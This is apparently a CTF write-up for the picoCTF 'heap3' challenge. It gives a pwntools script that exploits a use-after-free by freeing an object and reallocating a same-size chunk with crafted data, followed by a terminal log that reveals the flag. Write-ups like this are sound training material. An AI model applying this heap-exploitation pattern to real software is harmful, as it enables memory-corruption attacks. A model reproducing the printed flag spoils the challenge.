## heap3

```exploit.py
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
from pwn import *

exe = context.binary = ELF(args.EXE or './chall')




def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

gdbscript = '''
b *main
b *init

# after init()
b *main+55
'''.format(**locals())

# -- Exploit goes here --

# io = start()

io = remote('chatelaine.cylabacademy.net', 39809)

# CHOICE: FREE CHUNK X
payload = b'5'
io.sendline(payload)

# CHOICE: ALLOCATE CHUNK
payload1 = b'2' 
io.sendline(payload1) 
chunksize = b'36'
io.sendline(chunksize)
data_for_flag = b'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaapico'
io.sendline(data_for_flag)

# CHOICE: CHECK WIN
payload2 = b'4'
io.sendline(payload2)


io.interactive()
```

```bash
khanh@LAPTOP-4AOS3DM5:~/CTF/picoCTF/heap3$ python exploit.py
[*] '/home/khanh/CTF/picoCTF/heap3/chall'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No
    Debuginfo:  Yes
[+] Opening connection to chatelaine.cylabacademy.net on port 39809: Done
[*] Switching to interactive mode

freed but still in use
now memory untracked
do you smell the bug?

1. Print Heap
2. Allocate object
3. Print x->flag
4. Check for win
5. Free x
6. Exit

Enter your choice:
1. Print Heap
2. Allocate object
3. Print x->flag
4. Check for win
5. Free x
6. Exit

Enter your choice: Size of object allocation: Data for flag:
1. Print Heap
2. Allocate object
3. Print x->flag
4. Check for win
5. Free x
6. Exit

Enter your choice: YOU WIN!!11!!
academy{now_thats_free_real_estate_95cc82ff}
[*] Got EOF while reading in interactive
$
```
